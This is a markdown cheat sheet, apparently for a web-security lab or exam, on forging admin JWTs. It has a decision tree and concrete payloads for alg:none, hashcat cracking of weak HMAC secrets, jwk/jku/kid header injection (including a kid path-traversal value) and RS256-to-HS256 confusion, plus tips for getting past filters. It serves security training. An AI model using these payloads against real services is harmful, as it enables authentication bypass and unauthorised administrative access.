# JWT Attacks

[← Back to index](../README.md) · Stage 2 (forge an admin token)

If your session is a JWT carrying your identity/role, a weak signature check lets you forge an admin token. Use the **JWT Editor** Burp extension.

> **The one rule:** Test whether the signature is actually verified *before* cracking anything — change a claim and leave the signature alone. If it's still accepted, you're done with no crypto.

## Decision tree

```mermaid
flowchart TD
  A["Change a claim, keep signature"] --> B{"Still accepted?"}
  B -->|yes| NONE["Signature not verified — just edit claims"]
  B -->|no| C{"Try alg none"}
  C -->|accepted| ANON["alg:none forgery"]
  C -->|rejected| D{"HMAC (HS256)?"}
  D -->|yes| WEAK["Brute the secret, re-sign"]
  D -->|RS256| E{"Header controls key?"}
  E -->|jwk/jku/kid| HDR["Inject your own key"]
  E -->|public key known| CONF["RS256 to HS256 confusion"]
  NONE --> WIN["Forge admin token"]
  ANON --> WIN
  WEAK --> WIN
  HDR --> WIN
  CONF --> WIN
```

## 1. Signature not verified / alg:none

```text
# not verified — edit claims, resend
{"sub":"administrator","role":"admin"}
# alg:none — strip the signature, keep the trailing dot
header: {"alg":"none","typ":"JWT"}  payload: {"sub":"administrator"}
```

## 2. Weak HMAC secret

```bash
hashcat -m 16500 token.jwt /path/to/wordlist
# JWT Editor: add the cracked secret as a symmetric key, edit claims, sign
```

## 3. Header-injected keys (jwk / jku / kid)

```text
jwk  -> JWT Editor "Embedded JWK" attack
jku  -> host your JWK Set on the exploit server, point jku at it
kid  -> "kid":"../../../../../../dev/null"   then sign with an empty key (or SQLi in kid)
```

## 4. Algorithm confusion (RS256 → HS256)

Get the RSA public key (often `/jwks.json`), then sign an HS256 token using that public key as the HMAC secret — a server that doesn't pin the algorithm verifies it. JWT Editor → "Sign" with HS256, secret = public key.

## Troubleshooting

- **Tamper rejected** → signature verified; move to alg:none / weak-key / header attacks.
- **alg:none rejected** → try `None`, `nOnE` capitalisation.
- **Hashcat no hit** → pivot to RS256 confusion or header injection.
- **jku blocked** → place JWKS on an allowed host, or use the `@`/fragment tricks (see SSRF).
- **RS256 confusion fails** → match the public-key format exactly (PEM, trailing newline).
